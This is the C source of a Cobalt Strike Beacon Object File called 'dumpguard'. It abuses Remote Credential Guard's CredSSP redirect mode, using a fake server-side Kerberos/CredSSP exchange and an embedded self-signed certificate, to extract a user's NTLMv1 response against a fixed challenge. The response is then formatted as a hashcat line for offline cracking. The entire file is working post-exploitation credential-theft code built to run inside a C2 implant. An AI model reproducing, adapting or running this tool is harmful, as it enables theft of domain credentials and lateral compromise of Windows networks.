//dumpguard.c - bof entry point for dumpguard
//remote credential guard ntlmv1 extraction via 4-round credssp negotiation

#include "beacon.h"
#include "dg_types.h"
#include "dg_buffer.h"
#include "dg_api.h"
#include "dg_server.h"
#include "dg_ntlm_extract.h"

//embedded self-signed cert rcgtest2
static const uint8_t RcgTest_SelfSignedCert[] = {
    0x0B,0x03,0x00,0x00,
    0x30, 0x82, 0x03, 0x07, 0x30, 0x82, 0x01, 0xef, 0xa0, 0x03, 0x02, 0x01,
    0x02, 0x02, 0x14, 0x49, 0x2d, 0x1c, 0xad, 0xcc, 0x3a, 0x6c, 0xe3, 0xbf,
    0xa3, 0x92, 0xb7, 0x5d, 0x44, 0xa1, 0x4b, 0xc4, 0x1e, 0xbb, 0x7c, 0x30,
    0x0d, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x0b,
    0x05, 0x00, 0x30, 0x13, 0x31, 0x11, 0x30, 0x0f, 0x06, 0x03, 0x55, 0x04,
    0x03, 0x0c, 0x08, 0x52, 0x63, 0x67, 0x54, 0x65, 0x73, 0x74, 0x32, 0x30,
    0x1e, 0x17, 0x0d, 0x32, 0x35, 0x31, 0x32, 0x30, 0x34, 0x30, 0x39, 0x34,
    0x30, 0x30, 0x38, 0x5a, 0x17, 0x0d, 0x32, 0x36, 0x31, 0x32, 0x30, 0x34,
    0x30, 0x39, 0x34, 0x30, 0x30, 0x38, 0x5a, 0x30, 0x13, 0x31, 0x11, 0x30,
    0x0f, 0x06, 0x03, 0x55, 0x04, 0x03, 0x0c, 0x08, 0x52, 0x63, 0x67, 0x54,
    0x65, 0x73, 0x74, 0x32, 0x30, 0x82, 0x01, 0x22, 0x30, 0x0d, 0x06, 0x09,
    0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x01, 0x05, 0x00, 0x03,
    0x82, 0x01, 0x0f, 0x00, 0x30, 0x82, 0x01, 0x0a, 0x02, 0x82, 0x01, 0x01,
    0x00, 0xa8, 0x66, 0x6b, 0xd5, 0xc0, 0xf4, 0xe1, 0x9a, 0x54, 0x7d, 0x27,
    0xca, 0x2f, 0x3c, 0xb8, 0xd7, 0xa1, 0xda, 0xe8, 0xcf, 0x08, 0xc0, 0x4f,
    0xf8, 0x25, 0x87, 0x47, 0x0b, 0x61, 0x7d, 0xcb, 0xd7, 0x83, 0x04, 0xd4,
    0xee, 0xf1, 0x60, 0xb8, 0x38, 0x2a, 0x0a, 0x94, 0xf8, 0xaf, 0xed, 0xf0,
    0x4c, 0x54, 0x0c, 0xfa, 0xdc, 0x75, 0xf0, 0x93, 0x84, 0xdd, 0xf4, 0xea,
    0xd8, 0x6c, 0x1e, 0xe6, 0xdd, 0xa4, 0xcf, 0x60, 0x39, 0xea, 0x75, 0x55,
    0xa3, 0x4c, 0x93, 0xff, 0x29, 0x77, 0xcd, 0xf7, 0x5b, 0xaf, 0x98, 0x9e,
    0x5c, 0x39, 0xd2, 0x42, 0xec, 0xb4, 0xda, 0x1f, 0x73, 0xaa, 0x81, 0x63,
    0xa7, 0xe3, 0x67, 0x22, 0xe5, 0x5d, 0x79, 0x7e, 0x2d, 0xa0, 0xf5, 0xb5,
    0x18, 0x3a, 0xbe, 0x19, 0x37, 0x46, 0x4e, 0xd5, 0x64, 0xf2, 0x5e, 0x96,
    0x59, 0xc8, 0xb3, 0x85, 0x03, 0xed, 0x55, 0xa2, 0x21, 0x81, 0xff, 0xd8,
    0x87, 0x5d, 0xc0, 0x54, 0xc9, 0x81, 0x13, 0x7b, 0xb1, 0xc6, 0x52, 0x22,
    0x15, 0xff, 0x07, 0xef, 0x4c, 0xac, 0x80, 0x92, 0xdd, 0xf5, 0xc2, 0xf2,
    0x09, 0xeb, 0xd1, 0x4a, 0x32, 0x1f, 0x28, 0xae, 0x39, 0x48, 0x3b, 0x78,
    0xd6, 0xba, 0x61, 0x1b, 0x4d, 0x93, 0x8a, 0x86, 0xf7, 0x3d, 0x32, 0xc8,
    0x64, 0x55, 0x5c, 0xf3, 0x68, 0x4f, 0x9e, 0xab, 0xcf, 0x90, 0xf7, 0x26,
    0xf2, 0x45, 0x04, 0xa5, 0x8a, 0x6a, 0xf4, 0x31, 0x28, 0xb7, 0x2f, 0x0f,
    0x31, 0xd0, 0x30, 0x37, 0x40, 0x48, 0x11, 0xa3, 0xd6, 0x25, 0x93, 0x5b,
    0x84, 0x1d, 0x2b, 0x0d, 0x09, 0xed, 0xa3, 0x8d, 0x36, 0x21, 0x70, 0x65,
    0x30, 0x9a, 0x3c, 0x1f, 0xcf, 0xbc, 0x97, 0x68, 0x23, 0x60, 0x4a, 0xdc,
    0xef, 0x1b, 0x29, 0x82, 0x02, 0xd0, 0xfd, 0xf4, 0x71, 0x9d, 0x99, 0x0d,
    0xaf, 0x43, 0xb7, 0xce, 0x2f, 0x02, 0x03, 0x01, 0x00, 0x01, 0xa3, 0x53,
    0x30, 0x51, 0x30, 0x1d, 0x06, 0x03, 0x55, 0x1d, 0x0e, 0x04, 0x16, 0x04,
    0x14, 0x18, 0x7d, 0x17, 0xbc, 0xd7, 0xeb, 0x88, 0x81, 0xf3, 0xce, 0xea,
    0xa5, 0x22, 0x05, 0xd6, 0xbe, 0x41, 0xde, 0xbe, 0xed, 0x30, 0x1f, 0x06,
    0x03, 0x55, 0x1d, 0x23, 0x04, 0x18, 0x30, 0x16, 0x80, 0x14, 0x18, 0x7d,
    0x17, 0xbc, 0xd7, 0xeb, 0x88, 0x81, 0xf3, 0xce, 0xea, 0xa5, 0x22, 0x05,
    0xd6, 0xbe, 0x41, 0xde, 0xbe, 0xed, 0x30, 0x0f, 0x06, 0x03, 0x55, 0x1d,
    0x13, 0x01, 0x01, 0xff, 0x04, 0x05, 0x30, 0x03, 0x01, 0x01, 0xff, 0x30,
    0x0d, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x0b,
    0x05, 0x00, 0x03, 0x82, 0x01, 0x01, 0x00, 0x34, 0x81, 0x6d, 0xc0, 0x85,
    0xa4, 0x9e, 0x84, 0xf1, 0xb2, 0xb2, 0x99, 0x9e, 0xf4, 0x0b, 0x30, 0x89,
    0x38, 0xfc, 0xe5, 0xb0, 0x09, 0x37, 0x72, 0xd2, 0x47, 0xee, 0xa2, 0x1e,
    0xae, 0x5a, 0xa9, 0x30, 0xc0, 0x1d, 0x8b, 0x3a, 0x1a, 0x34, 0xcf, 0x42,
    0x1c, 0x20, 0xe3, 0x58, 0x70, 0x94, 0x0c, 0x7f, 0x85, 0xc5, 0x18, 0x07,
    0xa4, 0x1b, 0x0b, 0xb4, 0x2e, 0xd9, 0x41, 0x19, 0x75, 0xba, 0x62, 0xa8,
    0x32, 0x07, 0xee, 0x6a, 0xd3, 0xf5, 0x8f, 0x89, 0x0e, 0xc0, 0xbf, 0xa9,
    0xb5, 0x0e, 0xbc, 0x91, 0xe9, 0x38, 0x69, 0x9a, 0xc4, 0xc6, 0x7e, 0x08,
    0xba, 0x37, 0xec, 0xbf, 0x32, 0x94, 0xd2, 0x92, 0xce, 0xd4, 0x90, 0x45,
    0xe9, 0xf3, 0x81, 0x30, 0x57, 0x16, 0x94, 0x0c, 0x81, 0xbc, 0xc9, 0x83,
    0x85, 0xd8, 0x69, 0xef, 0xcc, 0x75, 0x84, 0x26, 0x81, 0x6c, 0xe8, 0xa4,
    0x95, 0xe9, 0x51, 0x81, 0x61, 0x74, 0x93, 0x4d, 0x1e, 0x50, 0xbc, 0xd4,
    0xfc, 0x07, 0xe4, 0xb6, 0x4c, 0xfe, 0x68, 0x77, 0xbd, 0x55, 0x28, 0xd7,
    0xde, 0xc0, 0xe4, 0x3c, 0x6d, 0x7f, 0x1b, 0x2a, 0x92, 0x3f, 0x52, 0x5a,
    0x40, 0xfd, 0xb9, 0x02, 0xee, 0x39, 0x89, 0x59, 0x49, 0x47, 0x24, 0xfd,
    0xd0, 0x46, 0x5b, 0x63, 0x55, 0x19, 0xaf, 0x90, 0x24, 0x3c, 0xa6, 0xdb,
    0x4e, 0x0b, 0x29, 0x90, 0xbd, 0xad, 0xdb, 0x0d, 0x38, 0xf0, 0xfd, 0xab,
    0xc1, 0x7a, 0xec, 0x4d, 0xa3, 0xba, 0x5d, 0x5a, 0xed, 0x38, 0xa0, 0x32,
    0x38, 0x74, 0x83, 0x69, 0xf5, 0xb7, 0xc8, 0x02, 0xe4, 0x24, 0xa5, 0x81,
    0xc3, 0x8f, 0xa5, 0xfa, 0xaa, 0x8d, 0x1e, 0x57, 0xf9, 0x15, 0xeb, 0xf3,
    0x16, 0xb2, 0xfd, 0xca, 0x91, 0xf1, 0x3b, 0x4d, 0xcb, 0x96, 0xa5, 0x97,
    0x3c, 0xe9, 0x18, 0x53, 0x68, 0x09, 0x7a, 0x2b, 0xc8, 0x45, 0xa6
};

//credssp cred structures
typedef enum _CREDSSP_SUBMIT_TYPE {
    CredsspPasswordCreds        = 2,
    CredsspSchannelCreds        = 4,
    CredsspCertificateCreds     = 13,
    CredsspSubmitBufferBoth     = 50,
    CredsspSubmitBufferBothOld  = 51,
    CredsspCredEx               = 100,
} CREDSSP_SUBMIT_TYPE;

typedef struct _CREDSSP_CRED {
    CREDSSP_SUBMIT_TYPE Type;
    PVOID               pSchannelCred;
    PVOID               pSpnegoCred;
} CREDSSP_CRED;

typedef struct _CREDSSP_CRED_EX {
    CREDSSP_SUBMIT_TYPE Type;
    ULONG               Version;
    ULONG               Flags;
    ULONG               Reserved;
    CREDSSP_CRED        Cred;
} CREDSSP_CRED_EX;

#define CREDSSP_CRED_EX_VERSION 0
#define CREDSSP_FLAG_REDIRECT   0x00000001


//helper to extract cert pubkey

static BOOL extract_cert_pubkey(DG_BUFFER* pubkeyOut)
{
    DgBufClear(pubkeyOut);

    //skip 4-byte length prefix
    const BYTE* certBuf = RcgTest_SelfSignedCert + 4;
    DWORD certLen = sizeof(RcgTest_SelfSignedCert) - 4;

    PCCERT_CONTEXT ctx = CRYPT32$CertCreateCertificateContext(
        X509_ASN_ENCODING | PKCS_7_ASN_ENCODING,
        certBuf, certLen);
    if (!ctx) {
        return FALSE;
    }

    CRYPT_BIT_BLOB* bit = &ctx->pCertInfo->SubjectPublicKeyInfo.PublicKey;
    if (bit->pbData && bit->cbData > 0) {
        DgBufInit(pubkeyOut, bit->cbData);
        DgBufAppend(pubkeyOut, bit->pbData, bit->cbData);
    }

    CRYPT32$CertFreeCertificateContext(ctx);
    return pubkeyOut->length > 0;
}


//helper to build spn from machine account

static void build_spn(const wchar_t* username, wchar_t* spnOut, uint32_t cap)
{
    //if username ends with $, build HOST/HOSTNAME
    uint32_t len = 0;
    while (username[len]) len++;

    if (len > 0 && username[len-1] == L'$') {
        //copy HOST/
        spnOut[0] = L'H'; spnOut[1] = L'O'; spnOut[2] = L'S';
        spnOut[3] = L'T'; spnOut[4] = L'/';

        //copy hostname uppercase without $
        uint32_t i;
        for (i = 0; i < len - 1 && i + 5 < cap - 1; i++) {
            wchar_t c = username[i];
            if (c >= L'a' && c <= L'z') c -= 32;
            spnOut[5 + i] = c;
        }
        spnOut[5 + i] = 0;
    } else {
        //default copy as-is
        uint32_t i;
        for (i = 0; i < len && i < cap - 1; i++) {
            spnOut[i] = username[i];
        }
        spnOut[i] = 0;
    }
}


//format nt response as hashcat line

static void format_ntlm_line(
    const wchar_t* domain,
    const wchar_t* user,
    const DG_BUFFER* ntResp,
    char* lineOut,
    uint32_t cap)
{
    static const char hex[] = "0123456789ABCDEF";
    uint32_t pos = 0;

    //domain\user
    for (uint32_t i = 0; domain[i] && pos < cap - 1; i++) {
        lineOut[pos++] = (char)domain[i];
    }
    if (pos < cap - 1) lineOut[pos++] = '\\';
    for (uint32_t i = 0; user[i] && pos < cap - 1; i++) {
        lineOut[pos++] = (char)user[i];
    }
    if (pos < cap - 2) { lineOut[pos++] = ':'; lineOut[pos++] = ':'; }

    //get hostname
    wchar_t hostW[64] = {0};
    DWORD hostLen = 64;
    KERNEL32$GetComputerNameW(hostW, &hostLen);
    for (uint32_t i = 0; hostW[i] && pos < cap - 1; i++) {
        lineOut[pos++] = (char)hostW[i];
    }
    if (pos < cap - 2) { lineOut[pos++] = ':'; lineOut[pos++] = ':'; }

    //nt response hex
    for (uint32_t i = 0; i < ntResp->length && pos < cap - 2; i++) {
        lineOut[pos++] = hex[ntResp->data[i] >> 4];
        lineOut[pos++] = hex[ntResp->data[i] & 0xF];
    }
    if (pos < cap - 1) lineOut[pos++] = ':';

    //fixed challenge
    const char* chal = "1122334455667788";
    for (uint32_t i = 0; chal[i] && pos < cap - 1; i++) {
        lineOut[pos++] = chal[i];
    }

    lineOut[pos] = 0;
}


//convert ansi to wide

static void ansi_to_wide(const char* src, wchar_t* dst, uint32_t dstCap)
{
    if (!dst || !dstCap) return;
    if (!src) { dst[0] = 0; return; }

    uint32_t i;
    for (i = 0; i < dstCap - 1 && src[i]; i++) {
        dst[i] = (wchar_t)(unsigned char)src[i];
    }
    dst[i] = 0;
}


//parse space separated args

static int parse_args(char* args, int alen, char** argv, int maxArgs)
{
    int argc = 0;
    int i = 0;

    while (i < alen && argc < maxArgs) {
        //skip whitespace
        while (i < alen && (args[i] == ' ' || args[i] == '\t' || args[i] == '\0')) i++;
        if (i >= alen) break;

        //start of arg
        argv[argc++] = &args[i];

        //find end of arg
        while (i < alen && args[i] != ' ' && args[i] != '\t' && args[i] != '\0') i++;

        //null terminate
        if (i < alen) args[i++] = '\0';
    }

    return argc;
}


//bof entry point

#ifdef BOF
void go(char* args, int alen)
{
    //debug show what we got
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] args=%p alen=%d", args, alen);

    if (args && alen > 0) {
        //show first few bytes as hex
        char hexbuf[128];
        int hpos = 0;
        for (int i = 0; i < alen && i < 32 && hpos < 120; i++) {
            hexbuf[hpos++] = "0123456789ABCDEF"[(unsigned char)args[i] >> 4];
            hexbuf[hpos++] = "0123456789ABCDEF"[(unsigned char)args[i] & 0xF];
            hexbuf[hpos++] = ' ';
        }
        hexbuf[hpos] = 0;
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] hex: %s", hexbuf);
    }

    //parse args: domain username password [spn]
    char* argv[8] = {0};
    int argc = parse_args(args, alen, argv, 8);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] argc=%d", argc);

    char* domainA = (argc > 0) ? argv[0] : NULL;
    char* usernameA = (argc > 1) ? argv[1] : NULL;
    char* passwordA = (argc > 2) ? argv[2] : NULL;
    char* spnA = (argc > 3) ? argv[3] : NULL;  //optional

    if (!domainA || !*domainA || !usernameA || !*usernameA || !passwordA || !*passwordA) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Usage: dumpguard <domain> <username> <password> [spn]");
        return;
    }

    //convert to wide
    wchar_t domain[128];
    wchar_t username[128];
    wchar_t password[256];
    wchar_t spn[256];

    ansi_to_wide(domainA, domain, 128);
    ansi_to_wide(usernameA, username, 128);
    ansi_to_wide(passwordA, password, 256);

    //use provided spn or build from username
    if (spnA && *spnA) {
        ansi_to_wide(spnA, spn, 256);
    } else {
        build_spn(username, spn, 256);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Domain: %ls", domain);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] User: %ls", username);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] SPN: %ls", spn);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] checkpoint 1: init APIs");

    //init dynamic apis
    if (!DgApiInit()) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Failed to initialize APIs");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] checkpoint 1b: init server ctx");

    //init server ctx
    DG_SERVER_CTX srvCtx;
    DgServerInit(&srvCtx, domain, username, password);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] checkpoint 2: acquire creds");

    //acquire tsssp creds
    CredHandle cred;
    TimeStamp exp;
    MSVCRT$memset(&cred, 0, sizeof(cred));
    MSVCRT$memset(&exp, 0, sizeof(exp));

    CREDSSP_CRED_EX credEx;
    MSVCRT$memset(&credEx, 0, sizeof(credEx));
    credEx.Type = CredsspCredEx;
    credEx.Version = CREDSSP_CRED_EX_VERSION;
    credEx.Flags = CREDSSP_FLAG_REDIRECT;
    credEx.Cred.Type = CredsspSubmitBufferBoth;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] checkpoint 3: calling AcquireCredentialsHandleW");
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] credEx.Type=%d credEx.Flags=0x%x", credEx.Type, credEx.Flags);

    //check if api pointer is valid
    extern DG_API_CONTEXT g_api;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] pAcquireCredentialsHandleW=%p", g_api.pAcquireCredentialsHandleW);

    if (!g_api.pAcquireCredentialsHandleW) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] AcquireCredentialsHandleW not resolved!");
        DgServerFree(&srvCtx);
        return;
    }

    SECURITY_STATUS sc = DgAcquireCredentialsHandleW(
        NULL, L"TSSSP",
        SECPKG_CRED_OUTBOUND, NULL,
        &credEx, NULL, NULL, &cred, &exp);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] checkpoint 4: AcquireCredentialsHandleW returned 0x%08X", sc);

    if (sc != SEC_E_OK) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] AcquireCredentialsHandle failed: 0x%08X", sc);
        DgServerFree(&srvCtx);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] checkpoint 5: extract cert pubkey");

    //extract cert pubkey for binding hash
    DG_BUFFER certPubKey = {0};
    if (!extract_cert_pubkey(&certPubKey)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Failed to extract cert public key");
        DgFreeCredentialsHandle(&cred);
        DgServerFree(&srvCtx);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] checkpoint 6: starting SSPI loop");

    //sspi negotiation loop
    CtxtHandle ctx;
    MSVCRT$memset(&ctx, 0, sizeof(ctx));

    const BYTE* certPtr = RcgTest_SelfSignedCert;
    ULONG certLen = sizeof(RcgTest_SelfSignedCert);

    BOOL firstRound = TRUE;
    int round = 0;
    DG_BUFFER srvIn = {0};
    BOOL done = FALSE;

    while (!done && round < 10) {
        round++;
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round %d", round);

        //setup input buffers
        SecBuffer inBufs[3];
        ULONG inCount = 0;
        MSVCRT$memset(inBufs, 0, sizeof(inBufs));

        if (firstRound) {
            inBufs[0].BufferType = SECBUFFER_PKG_PARAMS;
            inBufs[0].pvBuffer = (void*)certPtr;
            inBufs[0].cbBuffer = certLen;
            inCount = 1;
        } else {
            if (srvIn.data && srvIn.length > 0) {
                inBufs[0].BufferType = SECBUFFER_TOKEN;
                inBufs[0].pvBuffer = srvIn.data;
                inBufs[0].cbBuffer = srvIn.length;
            }
            inBufs[1].BufferType = SECBUFFER_TOKEN;
            inBufs[1].pvBuffer = (void*)certPtr;
            inBufs[1].cbBuffer = certLen;
            inCount = 3;
        }

        SecBufferDesc inDesc;
        inDesc.ulVersion = SECBUFFER_VERSION;
        inDesc.cBuffers = inCount;
        inDesc.pBuffers = inBufs;

        //output buffer
        SecBuffer outTok;
        MSVCRT$memset(&outTok, 0, sizeof(outTok));
        outTok.BufferType = SECBUFFER_TOKEN;

        SecBufferDesc outDesc;
        outDesc.ulVersion = SECBUFFER_VERSION;
        outDesc.cBuffers = 1;
        outDesc.pBuffers = &outTok;

        ULONG attrsOut = 0;
        TimeStamp ctxExp;

        BeaconPrintf(CALLBACK_OUTPUT, "[DG] About to call ISC, inCount=%d srvIn.len=%d", inCount, srvIn.length);

        sc = DgInitializeSecurityContextW(
            &cred,
            firstRound ? NULL : &ctx,
            spn,
            ISC_REQ_ALLOCATE_MEMORY,
            0,
            SECURITY_NATIVE_DREP,
            inCount ? &inDesc : NULL,
            0,
            &ctx,
            &outDesc,
            &attrsOut,
            &ctxExp);

        firstRound = FALSE;

        if (sc != SEC_E_OK && sc != SEC_I_CONTINUE_NEEDED &&
            sc != SEC_I_COMPLETE_NEEDED && sc != SEC_I_COMPLETE_AND_CONTINUE) {
            BeaconPrintf(CALLBACK_ERROR, "[DG] ISC failed: 0x%08X", sc);
            break;
        }

        //get client output
        DG_BUFFER c2s = {0};
        if (outTok.cbBuffer && outTok.pvBuffer) {
            DgBufInit(&c2s, outTok.cbBuffer);
            DgBufAppend(&c2s, (uint8_t*)outTok.pvBuffer, outTok.cbBuffer);
            DgFreeContextBuffer(outTok.pvBuffer);
        }

        if (sc == SEC_E_OK && c2s.length == 0) {
            done = TRUE;
            DgBufFree(&c2s);
            break;
        }

        //store tsssp ctx for ntlm extraction
        srvCtx.tssspCtxHigh = ctx.dwUpper;

        //clear previous server input
        DgBufFree(&srvIn);

        //server side processing
        if (round == 4) {
            //round 4 extract ntlm
            DG_BUFFER ntResp = {0};
            if (DgServerRound4(&srvCtx, &c2s, &ntResp)) {
                char line[512];
                format_ntlm_line(domain, username, &ntResp, line, 512);
                BeaconPrintf(CALLBACK_OUTPUT, "[DG] NTLMv1: %s", line);
                DgBufFree(&ntResp);
            } else {
                BeaconPrintf(CALLBACK_ERROR, "[DG] NTLM extraction failed");
            }
            done = TRUE;
        } else if (round == 3) {
            //round 3 pubkeyauth
            if (!DgServerRound3(&srvCtx, &c2s, &certPubKey, &srvIn)) {
                BeaconPrintf(CALLBACK_ERROR, "[DG] Round 3 failed");
                DgBufFree(&c2s);
                break;
            }
        } else if (round == 2) {
            //round 2 ap-req -> ap-rep
            if (!DgServerRound2(&srvCtx, &c2s, &srvIn)) {
                BeaconPrintf(CALLBACK_ERROR, "[DG] Round 2 failed");
                DgBufFree(&c2s);
                break;
            }
        } else if (round == 1) {
            //round 1 tgt-req -> tgt-reply
            if (!DgServerRound1(&srvCtx, &c2s, &srvIn)) {
                BeaconPrintf(CALLBACK_ERROR, "[DG] Round 1 failed");
                DgBufFree(&c2s);
                break;
            }
        }

        DgBufFree(&c2s);
    }

    //cleanup
    DgBufFree(&srvIn);
    DgBufFree(&certPubKey);
    DgDeleteSecurityContext(&ctx);
    DgFreeCredentialsHandle(&cred);
    DgServerFree(&srvCtx);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Done");
}
#endif
